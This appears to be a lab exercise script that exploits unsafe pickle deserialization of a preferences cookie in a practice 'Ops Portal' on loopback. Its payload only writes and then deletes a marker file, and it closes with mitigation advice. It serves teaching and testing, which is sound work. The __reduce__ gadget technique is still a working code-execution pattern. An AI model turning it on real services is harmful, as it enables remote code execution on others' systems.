#!/usr/bin/env python3
"""Exercise 16: the view-preferences cookie is unpickled on every page.

Lab exercise against your own PWNSAT-C3 Ops Portal on loopback.

backend/ops_portal/__init__.py, load_prefs(): the `ops_prefs` cookie is
base64-decoded and handed to pickle.loads() so the chrome can honour the
operator's table density and map layer. pickle is not a data format -- it is
a small program that the loader runs -- so a cookie is code.

The demonstration stays harmless on purpose: the payload writes one marker
file into the system temp directory and nothing else, and the script deletes
it afterwards. The point is to show that the cookie decided what the station
did, not to do anything with it.
"""
from __future__ import annotations

import argparse
import base64
import http.cookiejar
import os
import pathlib
import pickle
import tempfile
import time
import urllib.parse
import urllib.request

LAB_DEFAULT = "http://127.0.0.1:8000"


class Marker:
    """What a pickle really is: an object that names a callable to run."""

    def __init__(self, path: str) -> None:
        self.path = path

    def __reduce__(self):
        # A deliberately tame gadget: Path.write_text drops a file on disk,
        # proving the ops_prefs cookie was unpickled server-side.
        return (pathlib.Path(self.path).write_text,
                (f"written by the ops_prefs cookie at {time.strftime('%H:%M:%S')}\n",))


def sign_in(target: str, user: str, password: str):
    jar = http.cookiejar.CookieJar()
    client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    form = urllib.parse.urlencode({"username": user, "password": password}).encode()
    client.open(f"{target}/ops/login", form, timeout=10).read()
    return client, jar


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--target", default=LAB_DEFAULT)
    parser.add_argument("--user", default="operator")
    parser.add_argument("--password", default="pwnsat")
    args = parser.parse_args()

    marker = os.path.join(tempfile.gettempdir(), "pwnsat-exercise-16.txt")
    pathlib.Path(marker).unlink(missing_ok=True)

    client, jar = sign_in(args.target, args.user, args.password)
    print(f"[*] signed in as {args.user}")

    # What the page is for: preferences that survive between visits.
    normal = base64.b64encode(pickle.dumps({"density": "compact"})).decode()
    print(f"[*] a legitimate preferences cookie is just a pickled dict ({len(normal)} chars)")

    payload = base64.b64encode(pickle.dumps(Marker(marker))).decode()
    print(f"[*] the same cookie, carrying an object that names a callable ({len(payload)} chars)")

    request = urllib.request.Request(f"{args.target}/ops")
    for cookie in jar:
        request.add_header("Cookie", f"{cookie.name}={cookie.value}; ops_prefs={payload}")
    with urllib.request.urlopen(request, timeout=10) as response:
        response.read()
    print("[*] requested /ops once, with that cookie attached")

    if not os.path.exists(marker):
        print("[-] the marker was not written; is the cookie still unpickled?")
        return 1

    print(f"[+] the station ran it: {marker}")
    print(f"    {pathlib.Path(marker).read_text().strip()}")
    pathlib.Path(marker).unlink(missing_ok=True)
    print("    (marker removed)")

    print()
    print("[*] no upload, no shell metacharacter, no injected quote: the whole")
    print("    exercise is one header on one request.")
    print("[*] mitigation: never unpickle anything that came from outside.")
    print("    Keep preferences server-side against the session id, or")
    print("    serialise them as JSON and validate the fields on the way in.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
